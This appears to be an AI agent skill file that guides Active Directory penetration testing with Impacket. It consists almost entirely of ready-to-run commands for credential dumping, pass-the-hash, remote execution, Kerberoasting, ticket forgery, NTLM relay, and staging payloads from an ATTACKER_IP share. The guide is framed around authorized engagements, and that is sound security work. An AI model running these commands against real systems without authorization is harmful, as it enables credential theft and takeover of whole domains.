---
name: impacket-guide
description: Impacket toolkit comprehensive usage including secretsdump.py (DCSync, SAM dump), psexec.py/smbexec.py/wmiexec.py/atexec.py (remote execution), GetNPUsers.py (AS-REP roasting), GetUserSPNs.py (Kerberoasting), ntlmrelayx.py, mssqlclient.py, smbserver.py. Use when using Impacket tools for Active Directory exploitation.
---

# Impacket Guide

## Purpose

Provide comprehensive guidance for using the Impacket toolkit during Active Directory penetration testing engagements. Covers credential dumping with secretsdump.py, remote command execution via multiple protocols, Kerberos attacks, NTLM relay attacks, MSSQL exploitation, and SMB server setup for file staging. Impacket is one of the most essential toolkits for AD-focused penetration testing.

## Prerequisites

- Impacket installed (`pip install impacket` or from GitHub)
- Valid domain credentials (username/password or NTLM hash)
- Network connectivity to target domain controllers and member servers
- Understanding of Active Directory authentication protocols (NTLM, Kerberos)
- DNS resolution configured for the target domain
- Written authorization for Active Directory exploitation testing
- Python 3.8+ runtime environment

## Core Workflow

### Phase 1 - Credential Dumping with secretsdump.py

1. Dump credentials from domain controllers via DCSync
2. Extract SAM database from remote systems
3. Dump cached credentials and LSA secrets
4. Extract NTDS.dit database remotely

```bash
# DCSync attack (requires Replicating Directory Changes privileges)
# Dump all domain credentials
secretsdump.py DOMAIN/user:password@DC_IP

# DCSync specific user
secretsdump.py DOMAIN/user:password@DC_IP -just-dc-user krbtgt
secretsdump.py DOMAIN/user:password@DC_IP -just-dc-user Administrator

# DCSync with NTLM hash (pass-the-hash)
secretsdump.py DOMAIN/user@DC_IP -hashes LMHASH:NTHASH

# DCSync NTLM hashes only (no Kerberos keys)
secretsdump.py DOMAIN/user:password@DC_IP -just-dc-ntlm

# Dump SAM, LSA secrets, and cached credentials from remote host
secretsdump.py DOMAIN/admin:password@TARGET_IP

# Dump from local SAM/SYSTEM registry hives
secretsdump.py -sam SAM -system SYSTEM -security SECURITY LOCAL

# Dump from NTDS.dit file (offline)
secretsdump.py -ntds ntds.dit -system SYSTEM -hashes LMHASH:NTHASH LOCAL

# Dump with Kerberos authentication
secretsdump.py -k -no-pass DOMAIN/user@DC_FQDN

# Output format:
# user:rid:lmhash:nthash:::
# Example: Administrator:500:aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117...:::

# Save output to file
secretsdump.py DOMAIN/user:password@DC_IP -outputfile dump_results

# Dump only specific data
secretsdump.py DOMAIN/user:password@DC_IP -just-dc       # DC only (NTDS)
secretsdump.py DOMAIN/user:password@DC_IP -just-dc-user admin  # Specific user
secretsdump.py DOMAIN/user:password@TARGET_IP -sam         # SAM only
```

### Phase 2 - Remote Command Execution

1. Choose execution method based on available protocols and stealth requirements
2. Execute commands with psexec.py for interactive shell
3. Use smbexec.py for semi-interactive execution
4. Leverage wmiexec.py for stealthier command execution

```bash
# psexec.py - SMB-based remote execution (creates service, writes binary)
# Most reliable but most detectable
psexec.py DOMAIN/user:password@TARGET_IP
psexec.py DOMAIN/user:password@TARGET_IP cmd.exe
psexec.py DOMAIN/user@TARGET_IP -hashes LMHASH:NTHASH

# Execute specific command (non-interactive)
psexec.py DOMAIN/user:password@TARGET_IP "whoami /all"
psexec.py DOMAIN/user:password@TARGET_IP "ipconfig /all"

# smbexec.py - SMB-based execution (uses service, no binary upload)
# Slightly stealthier than psexec
smbexec.py DOMAIN/user:password@TARGET_IP
smbexec.py DOMAIN/user@TARGET_IP -hashes LMHASH:NTHASH

# Specify share for output
smbexec.py DOMAIN/user:password@TARGET_IP -share ADMIN$

# wmiexec.py - WMI-based execution (most stealthy of the three)
# No service creation, no binary upload
wmiexec.py DOMAIN/user:password@TARGET_IP
wmiexec.py DOMAIN/user@TARGET_IP -hashes LMHASH:NTHASH

# Execute single command
wmiexec.py DOMAIN/user:password@TARGET_IP "whoami"

# wmiexec with Kerberos
wmiexec.py -k -no-pass DOMAIN/user@TARGET_FQDN

# atexec.py - Task Scheduler-based execution
# Uses Windows Task Scheduler service
atexec.py DOMAIN/user:password@TARGET_IP "whoami"
atexec.py DOMAIN/user@TARGET_IP -hashes LMHASH:NTHASH "ipconfig"

# dcomexec.py - DCOM-based execution
# Uses DCOM (MMC20, ShellWindows, ShellBrowserWindow)
dcomexec.py DOMAIN/user:password@TARGET_IP
dcomexec.py -object MMC20 DOMAIN/user:password@TARGET_IP
dcomexec.py -object ShellWindows DOMAIN/user:password@TARGET_IP

# Execution method comparison:
# | Tool        | Protocol | Stealth | Interactive | Service Created |
# |-------------|----------|---------|-------------|-----------------|
# | psexec.py   | SMB      | Low     | Yes         | Yes (binary)    |
# | smbexec.py  | SMB      | Medium  | Semi        | Yes (no binary) |
# | wmiexec.py  | WMI      | High    | Semi        | No              |
# | atexec.py   | Task Sched| Medium | No          | Task created    |
# | dcomexec.py | DCOM     | Medium  | Semi        | No              |

# Common options for all execution tools:
# -codec utf-8              # Character encoding
# -target-ip TARGET_IP      # Specific target IP
# -port PORT                # Custom port
# -debug                    # Debug output
```

### Phase 3 - Kerberos Attacks

1. Perform AS-REP Roasting to find accounts without pre-authentication
2. Execute Kerberoasting to extract service ticket hashes
3. Manipulate Kerberos tickets for lateral movement
4. Forge tickets with obtained krbtgt hash

```bash
# AS-REP Roasting (GetNPUsers.py)
# Find accounts with "Do not require Kerberos preauthentication"

# With valid credentials - enumerate and roast
GetNPUsers.py DOMAIN/user:password -dc-ip DC_IP -request

# With user list (no credentials needed)
GetNPUsers.py DOMAIN/ -dc-ip DC_IP -usersfile users.txt -no-pass -request

# Output in Hashcat format
GetNPUsers.py DOMAIN/ -dc-ip DC_IP -usersfile users.txt \
  -no-pass -request -format hashcat -outputfile asrep_hashes.txt

# Output in John format
GetNPUsers.py DOMAIN/ -dc-ip DC_IP -usersfile users.txt \
  -no-pass -request -format john -outputfile asrep_john.txt

# Crack AS-REP hashes
hashcat -m 18200 -a 0 asrep_hashes.txt /usr/share/wordlists/rockyou.txt

# Kerberoasting (GetUserSPNs.py)
# Extract TGS tickets for service accounts

# Enumerate Kerberoastable accounts
GetUserSPNs.py DOMAIN/user:password -dc-ip DC_IP

# Request and save TGS hashes
GetUserSPNs.py DOMAIN/user:password -dc-ip DC_IP -request

# Output in Hashcat format
GetUserSPNs.py DOMAIN/user:password -dc-ip DC_IP \
  -request -outputfile kerberoast_hashes.txt

# Kerberoast with NTLM hash
GetUserSPNs.py DOMAIN/user -hashes LMHASH:NTHASH \
  -dc-ip DC_IP -request

# Target specific SPN
GetUserSPNs.py DOMAIN/user:password -dc-ip DC_IP \
  -request -target-domain DOMAIN

# Crack Kerberoast hashes
hashcat -m 13100 -a 0 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt
# For AES256:
hashcat -m 19700 -a 0 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt

# Ticket manipulation with ticketer.py
# Golden Ticket (requires krbtgt hash)
ticketer.py -nthash KRBTGT_NTHASH -domain-sid S-1-5-21-XXXXXXXXXX \
  -domain DOMAIN.LOCAL Administrator

# Silver Ticket (requires service account hash)
ticketer.py -nthash SERVICE_NTHASH -domain-sid S-1-5-21-XXXXXXXXXX \
  -domain DOMAIN.LOCAL -spn MSSQLSvc/server.domain.local Administrator

# Use forged ticket
export KRB5CCNAME=/path/to/Administrator.ccache
psexec.py -k -no-pass DOMAIN/Administrator@TARGET_FQDN

# getTGT.py - Request TGT with credentials
getTGT.py DOMAIN/user:password -dc-ip DC_IP
getTGT.py DOMAIN/user -hashes LMHASH:NTHASH -dc-ip DC_IP

# getST.py - Request Service Ticket
getST.py DOMAIN/user:password -spn MSSQLSvc/server.domain.local \
  -dc-ip DC_IP
```

### Phase 4 - NTLM Relay Attacks

1. Configure ntlmrelayx.py for credential relay
2. Set up responder or mitm6 for authentication capture
3. Relay captured credentials to target services
4. Leverage relay for code execution or credential dumping

```bash
# ntlmrelayx.py - NTLM Relay Attack

# Basic relay to SMB (requires SMB signing disabled on targets)
ntlmrelayx.py -t smb://TARGET_IP -smb2support

# Relay with command execution
ntlmrelayx.py -t smb://TARGET_IP -smb2support \
  -c "whoami > C:\\Windows\\Temp\\pwned.txt"

# Relay to multiple targets
ntlmrelayx.py -tf targets.txt -smb2support

# Relay to LDAP (for AD object manipulation)
ntlmrelayx.py -t ldap://DC_IP --delegate-access

# Relay to LDAP for adding computer account
ntlmrelayx.py -t ldap://DC_IP --add-computer NEWCOMPUTER$ PASSWORD

# Relay to MSSQL
ntlmrelayx.py -t mssql://SQL_SERVER -smb2support \
  -q "SELECT @@version"

# Relay to HTTP (ADCS web enrollment for ESC8)
ntlmrelayx.py -t http://CA_SERVER/certsrv/certfnsh.asp \
  --adcs --template DomainController

# Relay with SOCKs proxy (relay to multiple services)
ntlmrelayx.py -tf targets.txt -smb2support -socks

# Then use proxychains with relayed session:
# proxychains secretsdump.py DOMAIN/relayed_user@TARGET_IP

# IPv6 relay with mitm6
# Terminal 1: mitm6 for IPv6 DNS poisoning
mitm6 -d target.local

# Terminal 2: ntlmrelayx listening
ntlmrelayx.py -6 -t smb://TARGET_IP -smb2support -wh attacker.target.local

# Relay to dump credentials
ntlmrelayx.py -t smb://TARGET_IP -smb2support --dump-lsass
ntlmrelayx.py -t smb://TARGET_IP -smb2support --dump-gmsa

# Check for SMB signing (find relay targets)
# Hosts with signing NOT required are valid relay targets
crackmapexec smb NETWORK/24 --gen-relay-list relay_targets.txt
```

### Phase 5 - MSSQL and SMB Tools

1. Connect to MSSQL servers for database exploitation
2. Set up SMB servers for file staging
3. Enumerate SMB shares and access
4. Perform MSSQL-specific attacks

```bash
# mssqlclient.py - MSSQL interactive client

# Connect with credentials
mssqlclient.py DOMAIN/user:password@SQL_SERVER

# Connect with Windows authentication
mssqlclient.py DOMAIN/user:password@SQL_SERVER -windows-auth

# Connect with NTLM hash
mssqlclient.py DOMAIN/user@SQL_SERVER -hashes LMHASH:NTHASH -windows-auth

# Once connected:
# SQL> SELECT @@version;
# SQL> SELECT name FROM sys.databases;
# SQL> SELECT * FROM master..syslogins;

# Enable xp_cmdshell
# SQL> enable_xp_cmdshell
# SQL> xp_cmdshell whoami

# Execute OS commands
# SQL> xp_cmdshell "whoami /all"
# SQL> xp_cmdshell "ipconfig /all"
# SQL> xp_cmdshell "net user /domain"

# File read via MSSQL
# SQL> xp_cmdshell "type C:\Windows\System32\drivers\etc\hosts"

# Capture NetNTLM hash via MSSQL
# SQL> xp_dirtree "\\ATTACKER_IP\share"
# (Capture with Responder or ntlmrelayx)

# smbserver.py - Host files via SMB share

# Basic SMB server (anonymous access)
smbserver.py SHARENAME /path/to/files

# SMB2 support
smbserver.py SHARENAME /path/to/files -smb2support

# SMB server with authentication
smbserver.py SHARENAME /path/to/files -username user -password pass -smb2support

# Use case: host payloads for download from target
smbserver.py tools /opt/tools -smb2support
# On target: copy \\ATTACKER_IP\tools\payload.exe C:\Temp\

# smbclient.py - SMB client for share enumeration

# List shares
smbclient.py DOMAIN/user:password@TARGET_IP

# Connect to specific share
smbclient.py DOMAIN/user:password@TARGET_IP -share C$

# With NTLM hash
smbclient.py DOMAIN/user@TARGET_IP -hashes LMHASH:NTHASH

# Interactive commands:
# > shares           (list shares)
# > use C$           (connect to share)
# > ls               (list directory)
# > cd Windows       (change directory)
# > get file.txt     (download file)
# > put payload.exe  (upload file)

# reg.py - Remote registry operations
reg.py DOMAIN/user:password@TARGET_IP query -keyName HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run
```

### Phase 6 - Additional Impacket Tools

1. Use samrdump.py for user enumeration
2. Leverage lookupsid.py for SID enumeration
3. Use rpcdump.py for RPC endpoint mapping
4. Deploy additional Impacket utilities as needed

```bash
# samrdump.py - SAM Remote Interface enumeration
samrdump.py DOMAIN/user:password@TARGET_IP

# lookupsid.py - SID brute force
lookupsid.py DOMAIN/user:password@DC_IP
lookupsid.py DOMAIN/user:password@DC_IP 20000  # Check RIDs up to 20000

# rpcdump.py - RPC endpoint mapper
rpcdump.py DOMAIN/user:password@TARGET_IP

# services.py - Remote service management
services.py DOMAIN/user:password@TARGET_IP list
services.py DOMAIN/user:password@TARGET_IP start ServiceName
services.py DOMAIN/user:password@TARGET_IP create NewService \
  "cmd.exe /c whoami > C:\\temp\\output.txt"

# addcomputer.py - Add computer to domain
addcomputer.py DOMAIN/user:password -computer-name NEWPC$ \
  -computer-pass 'Password123!' -dc-ip DC_IP

# rbcd.py - Resource-Based Constrained Delegation
rbcd.py DOMAIN/user:password -delegate-to TARGET$ \
  -delegate-from CONTROLLED_COMPUTER$ -action write -dc-ip DC_IP

# findDelegation.py - Find delegation configurations
findDelegation.py DOMAIN/user:password -dc-ip DC_IP

# GetADUsers.py - Enumerate AD users
GetADUsers.py DOMAIN/user:password -dc-ip DC_IP -all

# ldapdomaindump (separate tool, works well with Impacket)
ldapdomaindump DOMAIN/user:password@DC_IP -o ldap_dump/

# Exchange-related
exchanger.py DOMAIN/user:password@EXCHANGE_SERVER
```

### Phase 7 - Authentication Methods and Troubleshooting

1. Configure different authentication methods
2. Handle Kerberos authentication issues
3. Troubleshoot common connection errors
4. Manage credential formats

```bash
# Authentication methods across all Impacket tools:

# Username and password
TOOL DOMAIN/user:password@TARGET

# NTLM hash (pass-the-hash)
TOOL DOMAIN/user@TARGET -hashes LMHASH:NTHASH
# If LM hash unknown, use empty LM hash:
TOOL DOMAIN/user@TARGET -hashes aad3b435b51404eeaad3b435b51404ee:NTHASH

# Kerberos authentication (requires valid TGT)
export KRB5CCNAME=/path/to/ticket.ccache
TOOL -k -no-pass DOMAIN/user@TARGET_FQDN
# Note: must use FQDN, not IP, for Kerberos

# AES key authentication
TOOL DOMAIN/user@TARGET -aesKey AES256_KEY

# Null session (anonymous)
TOOL ''@TARGET

# Common troubleshooting:

# DNS resolution issues (Kerberos requires proper DNS)
# Add target domain to /etc/resolv.conf or /etc/hosts
echo "DC_IP domain.local dc01.domain.local" >> /etc/hosts

# Clock skew (Kerberos is time-sensitive, max 5 min difference)
sudo ntpdate DC_IP

# SMB signing issues
# If relay fails: target has SMB signing required
# Check: crackmapexec smb TARGET --gen-relay-list

# NTLM hash format:
# LM:NT format is LMHASH:NTHASH
# Example: aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117...
# Empty LM hash: aad3b435b51404eeaad3b435b51404ee

# Debug mode for all tools
TOOL DOMAIN/user:password@TARGET -debug

# Specify target port
TOOL DOMAIN/user:password@TARGET -port 445
TOOL DOMAIN/user:password@TARGET -target-ip TARGET_IP
```

## Quick Reference

| Item | Detail |
|------|--------|
| DCSync | `secretsdump.py DOMAIN/user:pass@DC_IP` |
| SAM Dump | `secretsdump.py DOMAIN/admin:pass@TARGET` |
| PSExec Shell | `psexec.py DOMAIN/user:pass@TARGET` |
| WMI Exec | `wmiexec.py DOMAIN/user:pass@TARGET` |
| SMB Exec | `smbexec.py DOMAIN/user:pass@TARGET` |
| Kerberoast | `GetUserSPNs.py DOMAIN/user:pass -dc-ip DC -request` |
| AS-REP Roast | `GetNPUsers.py DOMAIN/ -usersfile users.txt -no-pass -request` |
| NTLM Relay | `ntlmrelayx.py -t smb://TARGET -smb2support` |
| MSSQL Client | `mssqlclient.py DOMAIN/user:pass@SQL -windows-auth` |
| SMB Server | `smbserver.py SHARE /path -smb2support` |
| Pass-the-Hash | `-hashes aad3b435b51404eeaad3b435b51404ee:NTHASH` |
| Kerberos Auth | `export KRB5CCNAME=ticket.ccache && -k -no-pass` |
| Golden Ticket | `ticketer.py -nthash KRBTGT_HASH -domain-sid SID -domain DOM user` |
| SID Lookup | `lookupsid.py DOMAIN/user:pass@DC` |

## Constraints

- Only use Impacket tools against systems explicitly authorized in the engagement scope
- DCSync attacks require Domain Admin or equivalent replication privileges
- PSExec and SMBExec create Windows services that leave forensic artifacts
- NTLM relay requires SMB signing to be disabled on the target (check first)
- Kerberos authentication requires proper DNS resolution and time synchronization
- Golden and Silver tickets persist until krbtgt or service account password changes
- Always document every tool execution, target, and credentials used
- Clean up any services, scheduled tasks, or files created during exploitation
- Never relay credentials to systems outside the authorized scope
- Protect all captured credential material with encryption and proper access controls
